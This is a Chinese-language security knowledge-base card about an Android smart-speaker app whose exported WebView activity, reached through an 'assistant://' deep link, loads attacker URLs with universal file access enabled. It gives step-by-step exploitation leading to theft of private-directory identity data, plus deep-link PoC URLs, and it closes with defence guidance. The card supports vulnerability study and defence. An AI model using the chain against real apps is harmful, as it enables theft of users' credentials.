---
id: mobile-android-exported-wvwebviewactivity-custom-scheme-universal-access-file-url-private-dir-leak
title: Android 导出 WVWebViewActivity + assistant:// 自定义 scheme（host h5_web_view，direct_address=url）：WebView 开 JS/file 访问与 setAllowUniversalAccessFromFileURLs(true) → 先加载 http 页下载恶意 html，再 load file:// 窃取私有目录身份信息
type: scenario
domain: mobile
path: mobile/android
technique: exported-wvwebviewactivity-scheme-universal-access-file-url-private-dir-leak
tags:
- android
- webview
- file-scheme
- universal-access
- exported-activity
- deep-link
- private-data-leak
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1436
  verified_at: '2026-12-20T18:50:58+08:00'
  notes: 已对照原文与图 22 核对：Manifest 中 WVWebViewActivity 导出 + assistant://h5_web_view scheme、direct_address 参数、setAllowUniversalAccessFromFileURLs(true)、http 跳板→落盘→file:// 二次加载两步链均与原文一致；dedup_review 复核对既有 file 域通用读卡（泛化配置），本卡触发组件/投递过程具体，append_scenario 成立（未实测）
url: /docs/mobile/android/mobile-android-exported-wvwebviewactivity-custom-scheme-universal-access-file-url-private-dir-leak/
draft: false
kb_aliases:
- WVWebViewActivity
- assistant:// scheme
- h5_web_view
- direct_address
- setAllowUniversalAccessFromFileURLs
- WebView file 域任意读
- 私有目录 身份信息
---

## 一句话结论

某智能音箱控制 APP（原文厂商 A）的 `WVWebViewActivity` 对外导出，可被自定义 scheme 从外部拉起：`assistant://hsend***Poc5_web_view?direct_address=url`；它把 `direct_address` 的 url 传入 Fragment 的 WebView 加载，且该 WebView 开了 JS 和 file 文件访问、并设置 `WebSettings.setAllowUniversalAccessFromFileURLs(true)`。攻击者先让 `direct_address` 指向自己服务器的任意 HTML（http），在页面里把恶意 html 下载到本地，再用 `file:///...` 让 WebView 加载本地恶意页面 → 因 universal access 允许 file 页面跨域读其它 file://（应用私有目录），从而窃取用户身份信息。

## 原理

- **导出的 Activity + 自定义 scheme**（图 22 AndroidManifest）：

  ```xml
  <activity android:name="com.***.tg.activity.WVWebViewActivity" ... >
      <intent-filter>
          <action android:name="android.intent.action.VIEW"/>
          <category android:name="android.intent.category.DEFAULT"/>
          <category android:name="android.intent.category.BROWSABLE"/>
          <data android:scheme="assistant" android:host="h5_web_view"/>
      </intent-filter>
  </activity>
  ```

- **行为**：`WVWebViewActivity` 接收外部 `direct_address` 的 url → 传给 Fragment 的 WebView 加载；该 Activity 对 WebView 开启 JavaScript 与 file 文件访问，并设置 `WebSettings.setAllowUniversalAccessFromFileURLs(true)`。
- **为什么能偷**：`setAllowUniversalAccessFromFileURLs(true)` 让 `file://` 页面可以跨域（universal access）请求其它 `file://` 资源；WebView 又不限制加载的 URL。攻击者用自己 http 页面做跳板（先在本地写出恶意 html），再让 WebView 加载该 `file://` 页面，页面 JS 就能读取 App 私有目录（含身份 token、配置等）。
- **原文给出的两个攻击 URL**：

  ```
  assistant://hsend***Poc5_web_view?direct_address=http://www.test.com
  assistant://hsend***Poc5_web_view?direct_address=file:///*/***.html
  ```

## 触发条件

- APP 的 `WVWebViewActivity` 导出并接受 `assistant://…?direct_address=`（host: h5_web_view）。
- WebView 开启 JS 与 file 文件访问，并 `setAllowUniversalAccessFromFileURLs(true)`。
- 攻击者能诱导受害者打开该 deeplink（外部浏览器/其他 APP/H5 跳转）。
- 能写恶意 html 到本地（或已知可写路径如外部存储）。

## 利用步骤

1. 构造 `assistant://hsend***Poc5_web_view?direct_address=http://www.test.com`（攻击者页面）。
2. 受害者打开 → WVWebViewActivity 加载攻击者 http 页面。
3. 页面 JS 把恶意 html 下载/写到本地文件。
4. 再打开 `assistant://…?direct_address=file:///…/evil.html` → WebView 加载本地恶意页面。
5. 恶意页面利用 `setAllowUniversalAccessFromFileURLs(true)` 读取 App 私有目录中的身份/配置（XHR/fetch），外带。
6. 用窃取的身份凭证登录/控制（见 IoT 身份劫持卡）。

## PoC

原文 AndroidManifest 片段（图 22，包名打码）：

```xml
<activity android:name="com.***.tg.activity.WVWebViewActivity" ...>
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.DEFAULT"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="assistant" android:host="h5_web_view"/>
  </intent-filter>
</activity>
```

```
assistant://hsend***Poc5_web_view?direct_address=http://www.test.com
assistant://hsend***Poc5_web_view?direct_address=file:///*/***.html
```

说明：原文未给出恶意 html 的 JS 与具体私有目录路径；本卡未复现。

## 变体与关联

- 既有通用卡：[[mobile-android-webview-file-universal-access-local-read]]（`setAllowUniversalAccessFromFileURLs(true)` 导致 file 域任意读）
- 同文 WebView JS 接口泄露：[[mobile-android-webview-javascriptinterface-url-contains-check-scan-identity-leak]]
- 其它导出 Activity/WebView 深链卡：[[mobile-android-exported-deeplink-webview-externalauth-callback-xss]]、[[mobile-android-webview-jsbridge-arbitrary-origin-credential-theft]]
- 边界：原文未给恶意 html 细节与私有目录具体路径（打码）。

## 检测与防御

- 不要导出 WebView Activity，或不要对外暴露「任意 url 加载」的 deeplink；对 direct_address 做 scheme/host 白名单。
- 关闭 `setAllowUniversalAccessFromFileURLs`（默认 false）；不需要时 `setAllowFileAccess(false)`；启用 WebView 安全配置。
- 检测：manifest 中导出的 WebView 组件与自定义 scheme；带 `file://` 或任意外部 url 的 deeplink；WebView 中 file 页面发起 XHR。
